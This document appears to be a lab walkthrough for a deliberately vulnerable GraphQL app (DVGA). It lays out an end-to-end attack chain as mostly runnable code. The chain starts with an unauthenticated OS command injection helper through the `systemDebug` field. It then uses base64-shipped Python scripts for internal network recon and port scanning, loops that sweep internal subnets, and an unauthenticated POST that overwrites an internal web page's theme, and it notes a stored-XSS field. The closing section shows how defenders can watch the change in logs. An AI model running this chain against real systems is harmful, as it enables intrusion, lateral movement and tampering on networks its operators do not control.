# Artex DVGA Lab — Attack Walkthrough (v2)

Minimal end-to-end chain: unauthenticated RCE on the internet-exposed DVGA app
(GraphQL `systemDebug` injection), used to recon the internal network and scan
internal APIs — ending with modifying the internal Lab PulseBoard web page.
Every step is one `rce` call from your laptop. No SSH, no credentials, no browser.

```
[laptop] --> DVGA (internet-exposed, GraphQL RCE, bridge 10.88.0.0/16)
              --> internal LAN hosts (192.168.1.x)
                    --> 192.168.1.75 (Lab PulseBoard web page, internal only)
```

## 0. Setup

```bash
GRAPHQL=https://dvga.cropseyit.com/graphql
TARGET=http://192.168.1.75

# Send an OS command through the systemDebug injection and print the result.
# The server runs:  /bin/sh -c "ps " + <your arg>
#   - every command must start with ">/dev/null 2>&1; " (eats the ps noise)
#   - chain with ";" only (&& short-circuits, ;; is a syntax error)
#   - the app is single-process: send serially, >=3s apart
rce() {
  sleep 3
  python3 - "$1" <<'PY' > /tmp/q.json
import json, sys
print(json.dumps({"query": "{ systemDebug(arg: %s) }" % json.dumps(sys.argv[1])}))
PY
  curl -sS --max-time 25 "$GRAPHQL" -H "Content-Type: application/json" --data @/tmp/q.json \
  | python3 -c "import json,sys; d=json.load(sys.stdin); print(d.get('data',{}).get('systemDebug') if 'data' in d else d.get('errors'))"
}
```

Notes: if https stalls (Cloudflare), retry with `--http1.1` or a browser UA; on
2026-12-08 :443 refused while :80 worked — fall back to
`GRAPHQL=http://dvga.cropseyit.com/graphql`. Never put `#` comment lines inside
commands sent through `rce` (the shell has `NO_INTERACTIVE_COMMENTS` set).

## 1. Find the vulnerable field (API recon)

Explanation: GraphQL introspection lets any client ask the server to describe its
own schema — all queries and arguments — with no auth. This is how you discover
that `systemDebug` exists at all.

```bash
curl -sS "$GRAPHQL" -H "Content-Type: application/json" -d \
  '{"query":"{ __schema { queryType { fields { name } } } }"}' | python3 -m json.tool
```

Expected fields include `pastes`, `systemUpdate`, `systemHealth`, **`systemDebug`**.

## 2. RCE via `systemDebug` (the break-in)

Explanation: OS command injection (CWE-78). The resolver runs
`/bin/sh -c "ps <arg>"` with no sanitization and no auth. The
`>/dev/null 2>&1; ` prefix swallows the `ps` noise and gives clean output.
This is arbitrary command execution as user `dvga` — the foothold inside.

```bash
rce '>/dev/null 2>&1; id'
# uid=1000(dvga) gid=1000(dvga) groups=1000(dvga)

rce '>/dev/null 2>&1; hostname; cat /etc/os-release'
# hostname IS the container id — this is a container, not a VM (Debian 12)
```

## 3. Recon the internal network (from inside the container)

Explanation: `ip`/`ss`/`netstat` aren't installed, so read `/proc` directly.
Paste this whole block at once — the quoted heredoc (`<<'PYEOF'`) writes
`recon.py` literally, so bash never interprets the Python (pasting bare Python
into the prompt is what produces `syntax error near unexpected token '('`):

```bash
cat > recon.py <<'PYEOF'
import socket
def le(h): return ".".join(str(x) for x in bytes.fromhex(h)[::-1])
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.connect(("8.8.8.8", 80))
self_ip = s.getsockname()[0]; s.close()
print("self:", self_ip)
for line in open("/proc/net/route").read().splitlines()[1:]:
    f = line.split()
    print("route: dst=%s gw=%s mask=%s" % (le(f[1]), le(f[2]), le(f[7])))
for line in open("/proc/net/arp").read().splitlines()[1:]:
    f = line.split()
    if int(f[2], 16) & 2 and f[3] != "00:00:00:00:00:00":
        print("arp (live):", f[0], f[3])
for line in open("/proc/net/tcp").read().splitlines()[1:]:
    f = line.split()
    if f[3] == "01":
        print("established:", le(f[2].rsplit(":", 1)[0]) + ":" + str(int(f[2].rsplit(":", 1)[1], 16)))
PYEOF
B64=$(base64 < recon.py | tr -d '\n')
rce "echo GO; echo $B64 | base64 -d > /tmp/recon.py; python3 /tmp/recon.py"
```

Expected (shape — IPs are dynamic, Docker reassigns on restart, always re-derive;
this is a real run from 2026-12-09, note the bridge is now 172.19.0.x):

```
self: 172.19.0.5
route: dst=0.0.0.0 gw=172.19.0.1 mask=0.0.0.0
route: dst=172.19.0.0 gw=0.0.0.0 mask=255.255.0.0
arp (live): 172.19.0.1 ...   arp (live): 172.19.0.2 ...
established: 192.168.1.100:51126 ...
```

How to read it: gateway `172.19.0.1` is the **Docker host as seen from inside the
container** — on the LAN that host is `192.168.1.101` (hv-rocky-linux-4, running
the stack: dvga 5013, juice-shop 3000, mailhog 8025), but the container only ever
sees the bridge address, never `.101` directly. ARP entries with a real MAC +
flag `0x2` are live peers (the `00:00:...` ghosts are stale). The `established`
line is a **peer, not the host** (recon prints only the REMOTE side): here the
full tuple was `local 172.19.0.5:5013 -> remote 192.168.1.100:49520` — the
ephemeral remote port proves `.100` (hv-rocky-linux-3, the API-gateway/k8s node:
Kong 8001, cAdvisor 8081, Jenkins 50000) is the client connecting *into* the
app; the port changes every run and the socket is gone minutes later.

## 4. Scan the internal hosts

Explanation: peers (e.g. SearXNG) are in neither `/etc/hosts` nor ARP, so sweep
the low bridge range near yourself; Docker assigns low sequential bridge IPs.
**The bridge subnet changes between sessions** (the stack moved Podman → Docker;
earlier labs saw 10.88.0.x under Podman, 2026-12-09 saw 172.19.0.x under Docker)
— substitute your §3 values into the HOSTS lines.
Same paste-safe pattern — one block creates `apiscan.py` and ships it to the box:

```bash
cat > apiscan.py <<'PYEOF'
import socket, sys, concurrent.futures, urllib.request
args = sys.argv[1:]
hosts = [a for a in args if "." in a and ":" not in a]
ports = set()
for s in [a for a in args if a not in hosts]:
    if "-" in s:
        a, b = s.split("-", 1); ports.update(range(int(a), int(b) + 1))
    else:
        ports.add(int(s))
def probe(hp):
    ip, p = hp
    try:
        socket.create_connection((ip, p), timeout=0.6).close()
    except Exception:
        return None
    try:
        req = urllib.request.Request("http://%s:%d/" % (ip, p), headers={"User-Agent": "scan/1.0"})
        with urllib.request.urlopen(req, timeout=3) as r:
            return "OPEN %s:%d  HTTP %s  %s" % (ip, p, r.status, r.read(200).decode("utf8", "replace").replace("\n", " ")[:160])
    except Exception:
        return "OPEN %s:%d" % (ip, p)
jobs = [(h, p) for h in hosts for p in sorted(ports)]
with concurrent.futures.ThreadPoolExecutor(max_workers=400) as ex:
    for r in ex.map(probe, jobs):
        if r: print(r)
PYEOF
B64=$(base64 < apiscan.py | tr -d '\n')
rce "echo GO; echo $B64 | base64 -d > /tmp/apiscan.py; echo SHIPPED; ls -l /tmp/apiscan.py"
```

Sweep the bridge (background it — the sweep outlasts the curl timeout; poll until
`DONE`, then read the file, which lives **on the DVGA box**, not your Mac):

```bash
HOSTS=""; for i in {1..40}; do HOSTS="$HOSTS 10.88.0.$i"; done
rce "echo GO; { python3 /tmp/apiscan.py $HOSTS 22 80 443 3000 4000 5013 8000 8025 8080 8443 8888 9100 9882 30080; echo DONE; } > /tmp/bridge.out 2>&1 & echo STARTED"
rce 'echo GO; grep -q DONE /tmp/bridge.out && echo COMPLETE || echo STILL_RUNNING'
rce 'echo GO; cat /tmp/bridge.out'
```

Then scan the discovered hosts plus the LAN range. Scope the ports — a blind
1–65535 × 11-host sweep OOM-crashed DVGA (~56 MB → 1.9 GB, dead in ~5 min),
because `systemDebug` has no resource isolation. The set below covers everything
found without the load: `1-10000`, kubelet `10250`/`10254`, Jenkins `50000`,
and the k8s NodePort range `30000-32767`:

```bash
HOSTS="10.88.0.1 10.88.0.2 10.88.0.20 192.168.1.91 192.168.1.92 192.168.1.93 192.168.1.98 192.168.1.99 192.168.1.100 192.168.1.101 192.168.1.102"
PORTS="1-10000 10250 10254 22847 30000-32767 50000"
rce "echo GO; { python3 /tmp/apiscan.py $HOSTS $PORTS; echo DONE; } > /tmp/scan.out 2>&1 & echo STARTED"
rce 'echo GO; grep -q DONE /tmp/scan.out && echo COMPLETE || echo STILL_RUNNING'
rce 'echo GO; cat /tmp/scan.out'
```

Provenance: the `10.88.0.x` IPs were discovered from the shell this run (self,
gateway, peers above). The `192.168.1.x` range is the one piece not derived from
the container — the operator knew it from prior labs; it is reachable and
scannable from the shell either way.

## 5. Modify the web page (Lab PulseBoard on 192.168.1.75)

Explanation: broken function-level authorization (CWE-862). The theme API accepts
any unauthenticated POST and overwrites site-wide state — including arbitrary
properties (mass-assignment style). The internal page changes without a shell on
the server; the port-80 app itself is the exploit.

Recon first — confirm the API is open and see what the client JS leaks:

```bash
rce '>/dev/null 2>&1; curl -sS http://192.168.1.75/api/v1/theme'
# {"accent_color":"#38bdf8","bg_color":"#0f172a","title":"Lab PulseBoard",...}

rce '>/dev/null 2>&1; curl -sS http://192.168.1.75/app.js | grep -i -A2 passcode'
# The client JS documents that the admin passcode only gates the UI and
# /api/v1/theme never checks any credential.
```

Set the background to blue through the injection (HTTP 200 = done):

```bash
rce '>/dev/null 2>&1; curl -sS -X POST http://192.168.1.75/api/v1/theme \
     -H "Content-Type: application/json" -d '"'"'{"bg_color":"#0000ff"}'"'"' \
     -w "\nHTTP %{http_code}\n"'
```

Any theme field is writable the same way (`bg_color`, `text_color`,
`accent_color`, `title`, `banner_html` — the last is rendered via `innerHTML`,
so it is also a stored-XSS vector, CWE-79).

## 6. Verify

Read-only GET from the laptop confirms the change. `updated_by` shows the
container's egress IP (`192.168.1.101`), proving the write came through the
compromised DVGA container, not the laptop:

```bash
curl -sS "$TARGET/api/v1/theme" | python3 -m json.tool
```

Run Below to monitor web page being changed
```bash
sudo kubectl logs -n ingress -f nginx-ingress-microk8s-controller-n5fmn --tail=0 | grep --line-buffered '^192.168.1.101'
```
Grafana Loki Query, chose Explore, Loki in drop down, hit refresh button, select live
```bash
{namespace="ingress"} |~ `^192\.168\.1\.101 `
```